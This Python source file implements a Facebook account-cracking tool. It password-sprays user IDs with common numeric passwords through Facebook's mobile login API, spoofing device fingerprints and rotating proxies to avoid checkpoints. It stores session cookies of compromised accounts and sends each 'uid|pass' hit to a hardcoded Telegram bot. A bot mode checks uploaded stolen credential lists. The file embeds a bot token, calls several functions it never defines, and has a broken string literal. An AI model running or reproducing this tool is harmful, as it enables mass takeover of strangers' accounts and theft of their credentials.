#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
𓆩 HERO 👑 OLD CLONE — v2.0 𓆪
Engine quét / clone UID Facebook, tối ưu tốc độ + hạn chế checkpoint.

Thay đổi so với bản cũ:
  - Mỗi UID = 1 fingerprint riêng (adid / device_id / family_device_id /
    machine_id / jazoest / UA / HNI), không dùng chung như bản cũ.
  - Xoay proxy/IP theo số request (proxies.txt), tự đánh dấu proxy chết.
  - Delay tự điều chỉnh (AIMD): checkpoint tăng -> giãn nhịp, giãn toàn cục
    khi có burst checkpoint; request trơn -> tự tăng tốc lại.
  - Giới hạn số password / UID (mặc định 2). Password lấy từ list pass phổ
    thông (123456, 1234567, 12345678...) theo độ phổ biến, không còn pass rác
    kiểu "1", "2", "3". Sửa list bằng menu [4] -> (6) hoặc passwords.txt.
  - Phân loại phản hồi: OK / CHECKPOINT / RATE-LIMIT / WRONG-PASS /
    NOT-FOUND / UNKNOWN -> xử lý riêng từng loại.
  - Thread-safe khi ghi file + đếm, thống kê realtime (req/s, tỉ lệ CP).
  - Sửa lỗi: global loop, session dùng lại quá lâu, không retry khi lỗi mạng.

  - Hit live: ghi ngay ra AHB-LIVE.txt (tong) + LIVE-<ngay>.txt (theo ngay),
    AHB-LIVE-full.txt (co ten / 2FA / duong dan cookie), va luu cookie tung
    acc vao cookies/<uid>.json + <uid>.txt (netscape). Menu (16) check lai
    cookie cu de biet acc nao con song, khong phai login lai tu dau.

Cấu hình: config.json (tự tạo) hoặc menu [4] SETTINGS.
Proxy: proxies.txt, mỗi dòng 1 proxy:
    host:port
    host:port:user:pass
    http://user:pass@host:port
    socks5://host:port
"""

import os
import sys
import json
import time
import uuid
import queue
import random
import threading
from datetime import datetime

# --------------------------------------------------------------------------
# DEPENDENCIES
# --------------------------------------------------------------------------
def _ensure(module, pip_name):
    try:
        __import__(module)
    except ImportError:
        print(f"[*] Installing {pip_name} ...")
        os.system(f"{sys.executable} -m pip install -q {pip_name}")


_ensure("requests", "requests")
import requests
from requests.adapters import HTTPAdapter
from requests.exceptions import RequestException

try:
    requests.packages.urllib3.disable_warnings()
except Exception:
    pass

from random import randint as rr

# --------------------------------------------------------------------------
# CẤU HÌNH
# --------------------------------------------------------------------------
DEFAULT_CFG = {
    "workers": 80,            # số luồng
    "pw_per_uid": 2,          # số password thử / UID (càng cao càng dễ CP)
    "delay_min": 0.02,        # giây, sàn delay
    "delay_max": 1.50,        # giây, trần delay khi bị đẩy
    "rotate_after": 12,       # đổi proxy sau N request / 1 session
    "retry": 2,               # retry khi lỗi mạng
    "timeout": 15,            # timeout mỗi request
    "cp_pause": 20,           # giây, tạm dừng toàn cục khi CP dồn dập
    "cp_burst": 6,            # số CP trong 20s để coi là burst
    "proxy_file": "proxies.txt",
    "uids_file": "uids.txt",
    # --- chong lap: moi lan chay = UID moi, khong quet lai acc cu ---
    "no_repeat": True,        # True: bo qua UID da quet o cac lan truoc
    "used_file": "used_uids.txt",   # noi luu lich su UID da quet
    # --- password list: pass pho thong, xep theo do pho bien (hay gap nhat truoc) ---
    # --- password list: CHI PASS SO (da bo het pass chu) ---
    "passwords": [
        # --- so lien tiep / so lap: nhom hay dung nhat VN + quoc te ---
        "123456", "1234567", "12345678", "123456789", "1234567890",
        "12345", "1234", "112233", "123123", "123321",
        "12341234",
        # --- so lap 6-8 ky tu ---
        "111111", "11111111", "000000", "00000000", "222222",
        "22222222", "333333", "33333333", "666666", "66666666",
        "888888", "88888888", "999999", "99999999", "121212",
        # --- to hop so quen thuoc (ban phim so, ngay thang, dao so) ---
        "131313", "654321", "456789", "789456", "123654",
        "147258", "147258369", "159357", "102030", "010203",
        "0123456789", "0987654321", "0123456", "0000000000",
    ],
    "pw_ver": 3,              # tang so nay khi doi list -> config cu tu bo list cu
    "pw_use_uid": False,      # True: thu them chinh UID / 6 so cuoi UID lam pass
    # --- Telegram: gui uid|pass|year ve chat ---
    "bot_token": "9285158944:AAEI58PoDZEBusHx_UsmNsQ9YcZXYyk-fK4
",
    "chat_id": "6297431283",
    "tele_enabled": True,      # bat/tat gui telegram
    "tele_send_cp": False,     # gui ca acc dinh checkpoint (mac dinh tat)
    "tele_delay": 0.8,         # giay giua 2 tin, tranh bi 429
    "tele_start_msg": True,    # gui tin bat dau khi chay
    # --- luu acc live ra file + luu cookie ---
    "save_live": True,         # ghi acc live ra AHB-LIVE.txt + LIVE-<ngay>.txt
    "save_cookie": True,       # luu cookie tung acc vao cookies/<uid>.json/.txt
    "cookie_dir": "cookies",
    "fetch_name": True,        # lay ten acc cho hit live (1 request / hit)
    "cookie_check_timeout": 12,
    # --- BOT TELEGRAM: nhan file .txt -> check live/die SLL -> gui lai .txt ---
    "bot_poll": False,          # True: tu bat bot ngay khi mo tool
    "bot_allowed": [],          # chat_id duoc dung bot (rong = chi chat_id o tren)
    "check_workers": 15,        # so acc check song song
    "check_mode": "MIX",        # POST / GET / MIX khi check login
    "check_report_every": 50,   # bao tien do moi N acc
    "check_dir": "check",       # noi chua file vao / ket qua cua bot
}


def _cfg_path():
    here = os.path.dirname(os.path.abspath(__file__))
    p = os.path.join(here, "config.json")
    if os.path.exists(p):
        return p
    return os.path.join(os.getcwd(), "config.json")


def _pw_file():
    here = os.path.dirname(os.path.abspath(__file__))
    return os.path.join(here, "passwords.txt")


def load_cfg():
    cfg = dict(DEFAULT_CFG)
    cfg["passwords"] = list(DEFAULT_CFG["passwords"])
    try:
        with open(_cfg_path(), "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, dict):
            same_ver = int(data.get("pw_ver", 0) or 0) == int(DEFAULT_CFG["pw_ver"])
            for k, v in data.items():
                if k in cfg and not isinstance(v, (list, dict)):
                    cfg[k] = type(cfg[k])(v) if not isinstance(cfg[k], bool) else bool(v)
                elif k == "passwords" and isinstance(v, list) and v:
                    # config cu (pw_ver khac) -> bo qua list cu, dung list moi
                    if same_ver:
                        cfg["passwords"] = [str(x) for x in v]
                elif k == "bot_allowed" and isinstance(v, list):
                    cfg["bot_allowed"] = [str(x).strip() for x in v if str(x).strip()]
    except Exception:
        pass

    # passwords.txt (moi dong 1 pass) se de len tat ca
    try:
        p = _pw_file()
        if os.path.exists(p):
            lines = []
            with open(p, "r", encoding="utf-8", errors="ignore") as f:
                for ln in f:
                    ln = ln.strip()
                    if ln and not ln.startswith("#"):
                        lines.append(ln)
            if lines:
                cfg["passwords"] = lines
    except Exception:
        pass

    cfg["pw_ver"] = DEFAULT_CFG["pw_ver"]
    return cfg


CFG = load_cfg()


def pick_passwords(uid, n):
    """Rut n password cho 1 UID.
    Pass cang dung dau list (cang pho bien) cang de duoc chon, nhung van co
    ti le roi xuong cac pass phia sau -> khong con chuyen "UID nao cung 1 pass".
    """
    pool = list(CFG["passwords"])
    if not pool:
        return []
    n = min(max(1, int(n)), len(pool) + 1)
    forced = [str(uid)] if CFG.get("pw_use_uid") else []
    n -= len(forced)
    weights = [1.0 / ((i + 1) ** 0.85) for i in range(len(pool))]
    picked, guard = [], 0
    while len(picked) < n and guard < n * 40:
        guard += 1
        i = random.choices(range(len(pool)), weights=weights, k=1)[0]
        if i not in picked:
            picked.append(i)
    pws = forced + [pool[i] for i in picked]
    random.shuffle(pws)
    return pws


def save_cfg():
    try:
        with open(_cfg_path(), "w", encoding="utf-8") as f:
            json.dump(CFG, f, ensure_ascii=False, indent=2)
        return True
    except Exception:
        return False


# --------------------------------------------------------------------------
# MÀU / UI
# --------------------------------------------------------------------------
R = "\033[0m"
W = "\033[1;37m"
G = "\033[38;5;46m"
Y = "\033[38;5;220m"
RD = "\033[38;5;196m"
PP = "\033[38;5;203m"
BB = "\033[38;5;45m"
LINE = "\033[38;5;48m" + "━" * 46 + R


def clr():
    os.system("clear" if os.name != "nt" else "cls")


def line():
    print(LINE)


def banner():
    clr()
    print(f"""{G}
      ░█████╗░  ██╗░░██╗  ██████╗░
      ██╔══██╗  ██║░░██║  ██╔══██╗
      ███████║  ███████║  ██████╦╝
      ██╔══██║  ██╔══██║  ██╔══██╗
      ██║░░██║  ██║░░██║  ██████╦╝
      ╚═╝░░╚═╝  ╚═╝░░╚═╝  ╚═════╝░
{R}""")


# --------------------------------------------------------------------------
# FINGERPRINT / HEADERS
# --------------------------------------------------------------------------
HEX = "0123456789abcdef"


def rhex(n=32):
    return "".join(random.choices(HEX, k=n))


def windows():
    aV = str(rr(10, 19))
    return random.choice([
        f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        f"(KHTML, like Gecko) Chrome/121.0.{rr(1, 7000)}.0 Safari/537.36",
        f"Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 "
        f"(KHTML, like Gecko) Chrome/124.0.{rr(4000, 7000)}.{rr(50, 200)} Safari/537.36",
        f"Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.{aV} "
        f"(KHTML, like Gecko) Chrome/{rr(90, 130)}.0.{rr(4000, 7000)}.{rr(50, 200)} Safari/537.{aV}",
    ])


def window1():
    return windows()


def fingerprint():
    """Một bộ dấu vân tay thiết bị hoàn chỉnh, dùng cho ĐÚNG 1 UID."""
    adid = rhex(32)
    return {
        "adid": adid,
        "device_id": "android-" + rhex(16),
        "family_device_id": str(uuid.uuid4()),
        "machine_id": rhex(24),
        "jazoest": "2" + str(sum(ord(c) for c in adid)),
        "ua": windows(),
        "net_hni": str(rr(20000, 40000)),
        "sim_hni": str(rr(20000, 40000)),
        "bandwidth": str(rr(20000000, 29999999)),
        "conn": random.choice(["MOBILE.LTE", "MOBILE.LTE", "MOBILE.HSPA", "MOBILE.4G"]),
        "group": random.choice(["5120", "1184", "1416", "2016"]),
        "country": random.choice(["US", "US", "VN", "TH", "PH", "ID"]),
    }


def headers_for(fp, form=True):
    h = {
        "User-Agent": fp["ua"],
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
        "X-FB-Net-HNI": fp["net_hni"],
        "X-FB-SIM-HNI": fp["sim_hni"],
        "X-FB-Connection-Type": fp["conn"],
        "X-Tigon-Is-Retry": "False",
        "x-fb-session-id": f"nid={rhex(8)};pid=Main;tid=132;",
        "x-fb-device-group": fp["group"],
        "X-FB-Friendly-Name": "authenticate",
        "X-FB-Request-Analytics-Tags": "graphservice",
        "X-FB-HTTP-Engine": "Liger",
        "X-FB-Client-IP": "True",
        "X-FB-Server-Cluster": "True",
        "x-fb-connection-bandwidth": fp["bandwidth"],
        "x-fb-connection-quality": "EXCELLENT",
        "Accept-Language": "en-US,en;q=0.9",
    }
    if form:
        h["Content-Type"] = "application/x-www-form-urlencoded"
    return h


ACCESS_TOKEN = "350685531728|62f8ce9f74b12f84c123cc23437a4a32"
API_KEY = "882a8490361da98702bf97a021ddc14d"

URL_POST = "https://b-graph.facebook.com/auth/login"
URL_GET = "https://b-api.facebook.com/method/auth.login"


def payload_for(fp, uid, pw):
    return {
        "adid": fp["adid"],
        "format": "json",
        "device_id": fp["device_id"],
        "cpl": "true",
        "family_device_id": fp["family_device_id"],
        "machine_id": fp["machine_id"],
        "jazoest": fp["jazoest"],
        "credentials_type": "device_based_login_password",
        "error_detail_type": "button_with_disabled",
        "source": "device_based_login",
        "email": str(uid),
        "password": str(pw),
        "access_token": ACCESS_TOKEN,
        "generate_session_cookies": "1",
        "meta_inf_fbmeta": "",
        "advertiser_id": str(uuid.uuid4()),
        "currently_logged_in_userid": "0",
        "locale": "en_US",
        "client_country_code": fp["country"],
        "method": "auth.login",
        "fb_api_req_friendly_name": "authenticate",
        "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler",
        "api_key": API_KEY,
    }


# --------------------------------------------------------------------------
# PHÂN LOẠI PHẢN HỒI
# --------------------------------------------------------------------------
CP_WORDS = (
    "checkpoint", "login_approvals", "two_factor", "two-factor",
    "security check", "we can't tell", "suspicious", "confirm your identity",
    "account_locked", "locked your account",
)
RATE_WORDS = (
    "rate limit", "too many", "please wait", "temporarily blocked",
    "try again later", "limit reached", "slow down", "429",
)
NOTFOUND_WORDS = (
    "user not found", "no such user", "doesn't exist", "does not exist",
    "user_not_found", "unknown user",
)
BADPASS_WORDS = (
    "password you entered", "incorrect password", "wrong password",
    "invalid password", "doesn't match", "did not match", "invalid credentials",
)


def classify(text):
    low = (text or "").lower()
    if '"session_key"' in low or "'session_key'" in low or '"access_token"' in low and "session" in low:
        return "ok"
    for w in CP_WORDS:
        if w in low:
            return "cp"
    for w in RATE_WORDS:
        if w in low:
            return "rate"
    for w in NOTFOUND_WORDS:
        if w in low:
            return "notfound"
    for w in BADPASS_WORDS:
        if w in low:
            return "bad"
    return "unknown"


# --------------------------------------------------------------------------
# TELEGRAM
# --------------------------------------------------------------------------
def tele_text(uid, pw, year, tag="✅ LIVE", note=""):
    s = f"{tag}\n{uid}|{pw}|{year or '?'}"
    if note:
        s += f"\n{note}"
    return s


class TelegramSender:
    """Queue + thread riêng -> worker không phải chờ mạng của Telegram."""

    def __init__(self):
        self.q = queue.Queue()
        self.lock = threading.Lock()
        self.seen = set()
        self.sent = 0
        self.failed = 0
        self.stop_evt = threading.Event()
        self.thread = None
        self.last_error = ""

    def enabled(self):
        return bool(CFG.get("tele_enabled") and CFG.get("bot_token")
                    and CFG.get("chat_id"))

    def start(self):
        if self.thread:
            return
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def send(self, text, key=None):
        if not self.enabled() or not text:
            return
        if key:
            with self.lock:
                if key in self.seen:
                    return
                self.seen.add(key)
        self.q.put(text)

    def raw(self, text):
        """Gui khong qua dedupe (tin bat dau / tong ket)."""
        if self.enabled() and text:
            self.q.put(text)

    def _loop(self):
        while not self.stop_evt.is_set():
            try:
                text = self.q.get(timeout=1.0)
            except queue.Empty:
                continue
            self._post(text)
            try:
                self.q.task_done()
            except Exception:
                pass
            time.sleep(max(0.0, float(CFG.get("tele_delay", 0.8))))

    def _post(self, text):
        url = f"https://api.telegram.org/bot{CFG['bot_token']}/sendMessage"
        payload = {
            "chat_id": str(CFG["chat_id"]),
            "text": text,
            "disable_web_page_preview": True,
        }
        for i in range(3):
            try:
                r = requests.post(url, data=payload, timeout=12)
                if r.status_code == 200:
                    with self.lock:
                        self.sent += 1
                    return True
                self.last_error = f"{r.status_code} {(r.text or '')[:160]}"
                if r.status_code == 429:
                    wait = 3
                    try:
                        wait = int(r.json()["parameters"]["retry_after"])
                    except Exception:
                        pass
                    time.sleep(min(max(wait, 1), 30))
                    continue
                if r.status_code in (400, 401, 403):
                    break
            except Exception as e:
                self.last_error = str(e)[:160]
            time.sleep(1.5 * (i + 1))
        with self.lock:
            self.failed += 1
        return False

    def flush(self, timeout=60):
        end = time.time() + timeout
        while not self.q.empty() and time.time() < end:
            time.sleep(0.25)
        time.sleep(max(0.0, float(CFG.get("tele_delay", 0.8))) + 0.4)

    def test(self):
        """Gui 1 tin test, tra (ok, mo ta)."""
        if not CFG.get("bot_token") or not CFG.get("chat_id"):
            return False, "Chua co bot_token / chat_id"
        try:
            me = requests.get(
                f"https://api.telegram.org/bot{CFG['bot_token']}/getMe",
                timeout=12,
            ).json()
            if not me.get("ok"):
                return False, f"Token sai: {str(me)[:140]}"
            info = me.get("result", {})
            r = requests.post(
                f"https://api.telegram.org/bot{CFG['bot_token']}/sendMessage",
                data={"chat_id": str(CFG["chat_id"]),
                      "text": "✅ Test OK — tool se gui uid|pass|year ve day."},
                timeout=12,
            )
            if r.status_code == 200:
                return True, f"@{info.get('username', '')} -> chat {CFG['chat_id']}"
            return False, f"{r.status_code} {(r.text or '')[:140]}"
        except Exception as e:
            return False, str(e)[:140]


TELE = TelegramSender()


# --------------------------------------------------------------------------
# BOT TELEGRAM — gui file .txt -> tu check live/die SLL -> gui lai file .txt
# --------------------------------------------------------------------------
BOT_HELP = (
    "🤖 CHECK LIVE/DIE SLL\n\n"
    "Gui 1 file .txt vao day (hoac .json), bot tu check roi gui lai file ket qua .txt.\n\n"
    "Dinh dang moi dong 1 acc:\n"
    "  uid|pass\n"
    "  uid|pass|year\n"
    "  hoac 1 dong JSON cookie (acc da luu)\n\n"
    "Lenh:\n"
    "/check  - huong dan dinh dang file\n"
    "/id     - lay chat id\n"
)

BOT_CHECK_HELP = (
    "📄 DINH DANG FILE\n\n"
    "Moi dong 1 acc, cach nhau bang |\n"
    "  100012345678|123456\n"
    "  100012345678|123456|2011\n\n"
    "Dong trong va dong bat dau bang # se bo qua.\n"
    "Khong can tieu de, khong can so thu tu.\n\n"
    "Ket qua bot gui ve gom 2 file .txt:\n"
    "  LIVE_<gio>.txt  -> uid|pass|year\n"
    "  DIE_<gio>.txt   -> uid|pass|ly do\n\n"
    "Ly do die: wrong_pass / checkpoint / not_found / no_cookie / login / net"
)


def check_dir():
    d = os.path.join(OUT, str(CFG.get("check_dir") or "check"))
    try:
        os.makedirs(d, exist_ok=True)
    except Exception:
        pass
    return d


def _bot_api(method, **params):
    tok = str(CFG.get("bot_token") or "")
    if not tok:
        return {"ok": False, "description": "Chua co bot_token"}
    url = f"https://api.telegram.org/bot{tok}/{method}"
    try:
        r = requests.post(url, data=params, timeout=45)
        try:
            return r.json()
        except Exception:
            return {"ok": False, "description": (r.text or "")[:160]}
    except Exception as e:
        return {"ok": False, "description": str(e)[:160]}


def _bot_say(chat_id, text):
    return _bot_api("sendMessage", chat_id=str(chat_id), text=text,
                    disable_web_page_preview="true")


def _bot_send_file(chat_id, path, caption=""):
    tok = str(CFG.get("bot_token") or "")
    try:
        with open(path, "rb") as fh:
            r = requests.post(
                f"https://api.telegram.org/bot{tok}/sendDocument",
                data={"chat_id": str(chat_id), "caption": caption[:900]},
                files={"document": (os.path.basename(path), fh, "text/plain")},
                timeout=300,
            )
        return r.status_code == 200
    except Exception:
        return False


def bot_allowed_ids():
    ids = []
    for v in (CFG.get("bot_allowed") or []):
        v = str(v).strip()
        if v and v not in ids:
            ids.append(v)
    if not ids:
        c = str(CFG.get("chat_id") or "").strip()
        if c:
            ids.append(c)
    return ids


def parse_check_line(line):
    """1 dong -> ('cookie', data) | ('login', uid, pw, year) | None (bo qua)."""
    s = (line or "").strip().lstrip("\ufeff")
    if not s or s.startswith("#") or s.startswith("//"):
        return None
    if s.startswith("{"):
        try:
            obj = json.loads(s)
        except Exception:
            return None
        if isinstance(obj, dict) and (obj.get("cookies") or obj.get("session_key_token")):
            return ("cookie", obj)
        return None
    s2 = s.replace("\t", "|").replace(";", "|")
    if "|" in s2:
        parts = [p.strip() for p in s2.split("|")]
    elif s2.count(":") == 1:
        parts = [p.strip() for p in s2.split(":")]
    elif "," in s2:
        parts = [p.strip() for p in s2.split(",")]
    else:
        parts = s2.split()
    parts = [p for p in parts if p != ""]
    if len(parts) < 2:
        return None
    uid, pw = parts[0], parts[1]
    year = parts[2] if len(parts) > 2 and parts[2].isdigit() else ""
    if not uid or not pw:
        return None
    return ("login", uid, pw, year)


def check_one_login(uid, pw, proxies, mode="MIX"):
    """Check 1 acc uid|pass. Tra (status, name, year, note)."""
    fp = fingerprint()
    proxy = proxies.get() if proxies else None
    sess = None
    year = creationyear(uid)
    for _ in range(int(CFG.get("retry", 2)) + 1):
        if sess is None:
            sess = make_session(proxy)
        try:
            r = do_request(sess, fp, uid, pw, mode)
        except RequestException:
            try:
                sess.close()
            except Exception:
                pass
            sess = None
            if proxies and proxy:
                proxies.mark_bad(proxy)
                proxy = proxies.get()
            time.sleep(random.uniform(0.3, 1.0))
            continue
        kind = classify(r.text)
        if r.status_code == 429:
            kind = "rate"
        if kind in ("rate", "unknown"):
            try:
                sess.close()
            except Exception:
                pass
            sess = None
            if proxies and proxy:
                proxies.mark_bad(proxy)
                proxy = proxies.get()
            time.sleep(random.uniform(0.6, 2.0))
            continue
        if sess is not None:
            try:
                sess.close()
            except Exception:
                pass
        if kind == "ok":
            info = parse_login(r.text)
            name = ""
            if CFG.get("fetch_name", True):
                try:
                    name = fetch_name(uid, info, fp)
                except Exception:
                    name = ""
            return "LIVE", name, year, "login"
        if kind == "cp":
            return "CP", "", year, "checkpoint"
        if kind == "bad":
            return "DIE", "", year, "wrong_pass"
        if kind == "notfound":
            return "DIE", "", year, "not_found"
        return "ERR", "", year, "unknown"
    return "ERR", "", year, "retry_out"


def check_one_cookie(data):
    """Check 1 dong JSON cookie. Tra (status, name, year, note)."""
    year = str(data.get("year") or "")
    try:
        ok, name, via = check_cookie_alive(data)
    except Exception as e:
        return "ERR", "", year, type(e).__name__.lower()
    if ok:
        return "LIVE", name, year, via or "cookie"
    return "DIE", "", year, via or "die"


class CheckJob:
    """1 file .txt -> check song song -> ghi file ket qua -> gui ve Telegram."""

    def __init__(self, chat_id, path, name=""):
        self.chat_id = str(chat_id)
        self.path = path
        self.name = name or os.path.basename(path)
        self.stop_evt = threading.Event()
        self.lock = threading.Lock()
        self.total = 0
        self.done = 0
        self.live = []
        self.die = []
        self.cp = 0
        self.err = 0

    def _rows(self):
        rows = []
        try:
            with open(self.path, "r", encoding="utf-8", errors="ignore") as f:
                for ln in f:
                    it = parse_check_line(ln)
                    if it:
                        rows.append(it)
        except Exception:
            return []
        return rows

    def run(self):
        rows = self._rows()
        self.total = len(rows)
        if not self.total:
            _bot_say(self.chat_id,
                     "❌ File rong hoac sai dinh dang.\n"
                     "Moi dong 1 acc:  uid|pass   hoac   uid|pass|year\n"
                     "Go /check de xem lai huong dan.")
            return False

        mode = str(CFG.get("check_mode") or "MIX").upper()
        if mode not in ("POST", "GET", "MIX"):
            mode = "MIX"
        proxies = None
        try:
            pf = str(CFG.get("proxy_file") or "")
            if pf:
                proxies = ProxyPool(pf)
        except Exception:
            proxies = None
        workers = max(1, min(60, int(CFG.get("check_workers", 15) or 15)))
        workers = min(workers, self.total)
        report = max(0, int(CFG.get("check_report_every", 50) or 0))

        _bot_say(self.chat_id,
                 f"🔎 Bat dau check {self.total} acc\n"
                 f"Thread: {workers} · Mode: {mode}"
                 + (f" · Proxy: {proxies.alive_count()}" if proxies else ""))

        q = queue.Queue()
        for row in rows:
            q.put(row)
        t0 = time.time()
        last_report = [time.time()]

        def _work():
            while not self.stop_evt.is_set():
                try:
                    row = q.get_nowait()
                except queue.Empty:
                    return
                try:
                    if row[0] == "cookie":
                        status, nm, year, note = check_one_cookie(row[1])
                        uid = str(row[1].get("uid") or "")
                        pw = str(row[1].get("pass") or "")
                        out_live = json.dumps(row[1], ensure_ascii=False)
                        out_die = uid or "?"
                    else:
                        status, nm, year, note = check_one_login(row[1], row[2], proxies, mode)
                        uid, pw = str(row[1]), str(row[2])
                        out_live = f"{uid}|{pw}|{year or row[3] or '?'}"
                        out_die = f"{uid}|{pw}"
                except Exception as e:
                    status, nm, year, note = "ERR", "", "", type(e).__name__.lower()
                    uid, pw, out_live, out_die = "?", "?", "", "?"

                with self.lock:
                    self.done += 1
                    if status == "LIVE":
                        self.live.append((out_live, nm, uid))
                    elif status == "CP":
                        self.cp += 1
                        self.die.append(f"{out_die}|checkpoint")
                    elif status == "DIE":
                        self.die.append(f"{out_die}|{note}")
                    else:
                        self.err += 1
                        self.die.append(f"{out_die}|{note}")
                    should = (report and self.done % report == 0
                              and time.time() - last_report[0] > 4)
                    nd, tot = self.done, self.total
                    lv = len(self.live)
                    if should:
                        last_report[0] = time.time()
                if should:
                    _bot_say(self.chat_id,
                             f"⏳ {nd}/{tot} · LIVE {lv} · DIE {nd - lv}")

        ths = [threading.Thread(target=_work, daemon=True) for _ in range(workers)]
        for t in ths:
            t.start()
        for t in ths:
            t.join()

        stamp = time.strftime("%Y%m%d-%H%M%S")
        base = os.path.splitext(os.path.basename(self.path))[0][:40]
        lp = os.path.join(check_dir(), f"LIVE_{base}_{stamp}.txt")
        dp = os.path.join(check_dir(), f"DIE_{base}_{stamp}.txt")
        try:
            with open(lp, "w", encoding="utf-8") as f:
                for ln, nm, uid in self.live:
                    f.write(ln + (f"  # {nm}" if nm else "") + "\n")
        except Exception:
            pass
        try:
            with open(dp, "w", encoding="utf-8") as f:
                if self.die:
                    f.write("\n".join(self.die) + "\n")
        except Exception:
            pass

        dur = time.time() - t0
        nlive, ndie = len(self.live), len(self.die)
        rate = (self.done / dur) if dur > 0 else 0
        head = (f"✅ XONG: {self.done} acc trong {dur:.0f}s ({rate:.1f} acc/s)\n"
                f"LIVE: {nlive}\nDIE: {ndie}" + (f" (CP: {self.cp})" if self.cp else "")
                + (f"\nLOI: {self.err}" if self.err else ""))
        _bot_say(self.chat_id, head)
        if nlive:
            _bot_send_file(self.chat_id, lp, f"LIVE {nlive} acc — uid|pass|year")
        if ndie:
            _bot_send_file(self.chat_id, dp, f"DIE {ndie} acc — uid|pass|ly do")
        if not nlive and not ndie:
            _bot_say(self.chat_id, "Khong co dong nao hop le.")
        return True


class TelegramBot:
    """Long-poll getUpdates -> nhan file .txt -> chay CheckJob."""

    def __init__(self):
        self.stop_evt = threading.Event()
        self.thread = None
        self.offset = self._load_offset()
        self.busy = threading.Lock()
        self.running = False

    def _offset_path(self):
        return os.path.join(OUT, "bot_offset.json")

    def _load_offset(self):
        try:
            with open(self._offset_path(), "r", encoding="utf-8") as f:
                return int(json.load(f).get("offset", 0) or 0)
        except Exception:
            return 0

    def _save_offset(self):
        try:
            with open(self._offset_path(), "w", encoding="utf-8") as f:
                json.dump({"offset": self.offset}, f)
        except Exception:
            pass

    def start(self):
        if self.thread and self.thread.is_alive():
            print(f"{Y}[i] Bot da chay san.{R}")
            return
        if not str(CFG.get("bot_token") or ""):
            print(f"{RD}[!] Chua co bot_token trong config.json{R}")
            return
        self.stop_evt.clear()
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()
        self.running = True
        print(f"{G}[+] Bot Telegram dang lang nghe file check...{R}")

    def stop(self):
        self.stop_evt.set()
        self.running = False

    def _loop(self):
        try:
            _bot_api("setMyCommands", commands=json.dumps([
                {"command": "start", "description": "Huong dan check live/die"},
                {"command": "check", "description": "Dinh dang file txt"},
                {"command": "id", "description": "Lay chat id"},
            ]))
        except Exception:
            pass
        while not self.stop_evt.is_set():
            js = _bot_api("getUpdates", offset=self.offset, timeout=25,
                          allowed_updates=json.dumps(["message"]))
            if not js.get("ok"):
                time.sleep(3)
                continue
            for up in js.get("result") or []:
                try:
                    self.offset = int(up.get("update_id", 0)) + 1
                    self._save_offset()
                except Exception:
                    pass
                try:
                    self._handle(up)
                except Exception:
                    pass

    def _handle(self, up):
        msg = up.get("message") or {}
        chat = (msg.get("chat") or {}).get("id")
        if chat is None:
            return
        chat = str(chat)
        allowed = bot_allowed_ids()
        if allowed and chat not in allowed:
            _bot_say(chat, f"⛔ Khong co quyen dung bot.\nChat id cua ban: {chat}\n"
                           f"Them id nay vao bot_allowed trong config.json.")
            return

        text = (msg.get("text") or "").strip()
        low = text.lower()
        if low in ("/start", "/help", "start"):
            _bot_say(chat, BOT_HELP)
            return
        if low == "/id":
            _bot_say(chat, f"Chat id: {chat}")
            return
        if low == "/check":
            _bot_say(chat, BOT_CHECK_HELP)
            return
        doc = msg.get("document")
        if doc:
            self._on_document(chat, doc)
            return
        if text:
            _bot_say(chat, "Gui file .txt (moi dong 1 acc: uid|pass) de check.\n"
                           "Go /check de xem huong dan.")

    def _on_document(self, chat, doc):
        name = str(doc.get("file_name") or "list.txt")
        size = int(doc.get("file_size") or 0)
        ext = os.path.splitext(name)[1].lower()
        if ext not in (".txt", ".json", ".csv", ""):
            _bot_say(chat, "Chi nhan file .txt hoac .json thoi.")
            return
        if size and size > 20 * 1024 * 1024:
            _bot_say(chat, "File lon hon 20MB, bot Telegram khong tai duoc. Chia nho gui lai.")
            return
        if not self.busy.acquire(blocking=False):
            _bot_say(chat, "⏳ Dang chay 1 file khac, doi xong roi gui lai.")
            return

        dst = ""
        try:
            js = _bot_api("getFile", file_id=doc.get("file_id"))
            if not js.get("ok"):
                _bot_say(chat, "Khong lay duoc file tu Telegram, gui lai giup minh.")
                self.busy.release()
                return
            fpath = js["result"]["file_path"]
            tok = str(CFG.get("bot_token") or "")
            url = f"https://api.telegram.org/file/bot{tok}/{fpath}"
            dst = os.path.join(check_dir(), f"in_{time.strftime('%Y%m%d-%H%M%S')}_{name}")
            with requests.get(url, timeout=300, stream=True) as r:
                r.raise_for_status()
                with open(dst, "wb") as fh:
                    for chunk in r.iter_content(65536):
                        fh.write(chunk)
        except Exception as e:
            _bot_say(chat, f"Loi tai file: {str(e)[:120]}")
            if dst and os.path.exists(dst):
                try:
                    os.remove(dst)
                except Exception:
                    pass
            self.busy.release()
            return

        _bot_say(chat, f"📥 Da nhan: {name}\nDang check, xong minh gui ket qua.")
        job = CheckJob(chat, dst, name)
        threading.Thread(target=self._run_job, args=(job,), daemon=True).start()

    def _run_job(self, job):
        try:
            job.run()
        except Exception as e:
            _bot_say(job.chat_id, f"Loi khi check: {str(e)[:150]}")
        finally:
            try:
                self.busy.release()
            except Exception:
                pass


BOT = TelegramBot()


def bot_menu():
    """Menu 5: chay bot check live/die SLL, Ctrl+C de dung."""
    banner()
    uname = ""
    try:
        me = requests.get(f"https://api.telegram.org/bot{CFG.get('bot_token', '')}/getMe",
                          timeout=12).json()
        if me.get("ok"):
            uname = "@" + str(me["result"].get("username") or "")
    except Exception:
        pass
    print(f"  {W}Bot            : {G}{uname or '--- (kiem tra bot_token)'}{R}")
    print(f"  {W}Chat duoc phep : {G}{', '.join(bot_allowed_ids()) or '---'}{R}")
    print(f"  {W}Threads        : {G}{CFG.get('check_workers', 15)}{R}")
    print(f"  {W}Thu muc        : {G}{check_dir()}{R}")
    line()
    print(f"  {Y}Gui 1 file .txt vao bot -> tu check live/die -> gui lai file .txt{R}")
    print(f"  {Y}Moi dong: uid|pass   hoac   uid|pass|year{R}")
    line()
    BOT.start()
